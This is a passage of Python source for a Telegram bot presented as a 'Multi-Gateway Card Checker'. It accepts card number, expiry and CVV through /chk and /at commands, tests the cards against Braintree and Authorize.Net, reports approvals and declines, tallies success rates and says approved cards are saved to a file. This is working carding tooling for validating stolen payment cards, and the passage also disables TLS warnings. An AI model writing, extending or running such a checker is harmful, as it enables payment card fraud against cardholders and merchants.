        f"• Success Rate: {(stats['approved']/stats['total']*100 if stats['total'] > 0 else 0):.1f}%\n\n"
        f"🔵 <b>Braintree:</b>\n"
        f"• Checked: {stats['braintree']['total']}\n"
        f"• Approved: {stats['braintree']['approved']}\n\n"
        f"🟢 <b>Authorize.Net:</b>\n"
        f"• Checked: {stats['authorize']['total']}\n"
        f"• Approved: {stats['authorize']['approved']}"
    )
    
    await update.message.reply_text(stats_message, parse_mode='HTML')


async def chk_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /chk command - Braintree"""
    user_id = update.effective_user.id
    
    if not is_authorized(user_id):
        await update.message.reply_text("❌ Unauthorized access!")
        return
    
    if context.args:
        lista = ' '.join(context.args)
    else:
        await update.message.reply_text(
            "❌ <b>Invalid Format</b>\n\n"
            "Usage: <code>/chk CC|MM|YY|CVV</code>\n"
            "Example: <code>/chk 4532015112830366|12|2025|123</code>",
            parse_mode='HTML'
        )
        return
    
    await process_card_check(update, lista, user_id, "braintree")


async def at_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /at command - Authorize.Net"""
    user_id = update.effective_user.id
    
    if not is_authorized(user_id):
        await update.message.reply_text("❌ Unauthorized access!")
        return
    
    if context.args:
        lista = ' '.join(context.args)
    else:
        await update.message.reply_text(
            "❌ <b>Invalid Format</b>\n\n"
            "Usage: <code>/at CC|MM|YY|CVV</code>\n"
            "Example: <code>/at 5425233430109903|06|2026|456</code>",
            parse_mode='HTML'
        )
        return
    
    await process_card_check(update, lista, user_id, "authorize")


async def process_card_check(update: Update, lista: str, user_id: int, gateway: str):
    """Process card checking"""
    cc, mes, ano, cvv = parse_card_info(lista)
    
    if not all([cc, mes, ano, cvv]):
        await update.message.reply_text(
            "❌ <b>Invalid Card Format</b>\n\n"
            "Please use format: <code>CC|MM|YY|CVV</code>\n"
            "Example: <code>4532015112830366|12|2025|123</code>",
            parse_mode='HTML'
        )
        return
    
    gateway_name = "Braintree" if gateway == "braintree" else "Authorize.Net"
    gateway_emoji = "🔵" if gateway == "braintree" else "🟢"
    
    checking_msg = await update.message.reply_text(
        f"🔄 <b>Checking Card...</b>\n\n"
        f"💳 <code>{cc}|{mes}|{ano}|{cvv}</code>\n"
        f"{gateway_emoji} <b>Gateway:</b> {gateway_name}\n\n"
        f"⏳ Please wait...",
        parse_mode='HTML'
    )
    
    if gateway == "braintree":
        result = check_card_braintree(lista)
    else:
        result = check_card_authorize(lista)
    
    update_stats(user_id, result["Status"], result["Gateway"])
    
    if "𝗔𝗽𝗽𝗿𝗼𝘃𝗲𝗱" in result["Status"]:
        response_message = (
            f"✅ <b>APPROVED</b> ✅\n\n"
            f"💳 <code>{cc}|{mes}|{ano}|{cvv}</code>\n\n"
            f"📝 <b>Response:</b> {result['Response']}\n"
            f"⏱ <b>Time:</b> {result['Took']}s\n"
            f"{gateway_emoji} <b>Gateway:</b> {result['Gateway']}\n"
            f"👤 <b>Checked by:</b> {update.effective_user.first_name}\n\n"
            f"💾 <b>Saved to:</b> {result['Gateway'].replace('.', '_')}_Approved.txt"
        )
    else:
        response_message = (
            f"❌ <b>DECLINED</b> ❌\n\n"
            f"💳 <code>{cc}|{mes}|{ano}|{cvv}</code>\n\n"
            f"📝 <b>Response:</b> {result['Response']}\n"
            f"⏱ <b>Time:</b> {result['Took']}s\n"
            f"{gateway_emoji} <b>Gateway:</b> {result['Gateway']}\n"
            f"👤 <b>Checked by:</b> {update.effective_user.first_name}"
        )
    
    await checking_msg.edit_text(response_message, parse_mode='HTML')


async def error_handler(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle errors"""
    logger.error(f"Update {update} caused error {context.error}")
    
    if update and update.effective_message:
        await update.effective_message.reply_text(
            "❌ <b>An error occurred!</b>\n\nPlease try again later.",
            parse_mode='HTML'
        )


def main():
    """Main entry point"""
    import urllib3
    urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)
    
    if BOT_TOKEN == "YOUR_BOT_TOKEN_HERE":
        print("ERROR: Please set your BOT_TOKEN in the script!")
        print("Get your token from @BotFather on Telegram")
        return
    
    print("Starting Multi-Gateway Card Checker Bot...")
    print("Braintree Gateway - Command: /chk")
    print("Authorize.Net Gateway - Command: /at")
    print(f"Credits: {CREDITS}")
    print("Initializing...\n")
    
    application = Application.builder().token(BOT_TOKEN).build()
    
    application.add_handler(CommandHandler("start", start_command))
    application.add_handler(CommandHandler("help", help_command))
    application.add_handler(CommandHandler("stats", stats_command))
    application.add_handler(CommandHandler("chk", chk_command))
    application.add_handler(CommandHandler("at", at_command))
    
    application.add_error_handler(error_handler)
    
    print("Bot started successfully!")
    print("Bot is now running... Press Ctrl+C to stop.\n")
    
    application.run_polling(allowed_updates=Update.ALL_TYPES)


if __name__ == "__main__":
    main()
